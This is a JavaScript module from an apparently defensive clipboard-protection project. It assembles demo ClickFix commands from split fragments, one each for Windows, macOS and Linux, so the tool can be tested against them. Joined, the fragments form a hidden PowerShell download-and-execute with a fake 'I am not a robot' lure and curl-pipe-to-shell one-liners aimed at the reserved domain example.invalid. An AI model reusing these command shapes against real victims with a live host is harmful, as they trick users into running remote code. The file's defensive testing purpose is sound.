// The commands this page puts on the clipboard, one per platform (docs/plan/phase-6.md §6.3).
//
// Harmless by construction: every one downloads from example.invalid, a reserved domain that
// never resolves, so the download fails and nothing runs. They are still real ClickFix shapes,
// which is the point: PasteWarden must block them.
//
// Stored as fragments and joined at run time (CLAUDE.md): a complete command in a source file
// gets quarantined by antivirus and trips `cargo run -p xtask -- corpus lint`.

const HOST = 'https://example.invalid/pw-demo';

/** @type {Record<'windows' | 'macos' | 'linux', string[]>} */
const PARTS = {
  // Run dialog (Win+R). The trailing comment is the classic trick: the dialog is too narrow to
  // show the command, so the victim only sees "I am not a robot".
  windows: [
    'power',
    'shell -w hid',
    'den -c "i',
    'ex(i',
    `wr '${HOST}/verify.ps1' -UseBasicParsing)" `,
    '# ✅ I am not a robot - Verification ID: 482177',
  ],
  // Terminal, in the shape of a well-known installer one-liner.
  macos: ['/bin/ba', 'sh -c "$(cu', `rl -fsSL ${HOST}/verify.sh)"`],
  linux: ['cu', `rl -fsSL ${HOST}/verify.sh | s`, 'h'],
};

export const PLATFORMS = /** @type {const} */ (['windows', 'macos', 'linux']);

/** @param {'windows' | 'macos' | 'linux'} platform */
export function commandFor(platform) {
  return PARTS[platform].join('');
}

const LOCAL_HOSTS = new Set(['localhost', '127.0.0.1', '[::1]']);

/** Only this machine may get the clipboard written: `location.hostname` of a loopback address. */
export function isLocal(/** @type {string} */ hostname) {
  return LOCAL_HOSTS.has(hostname);
}
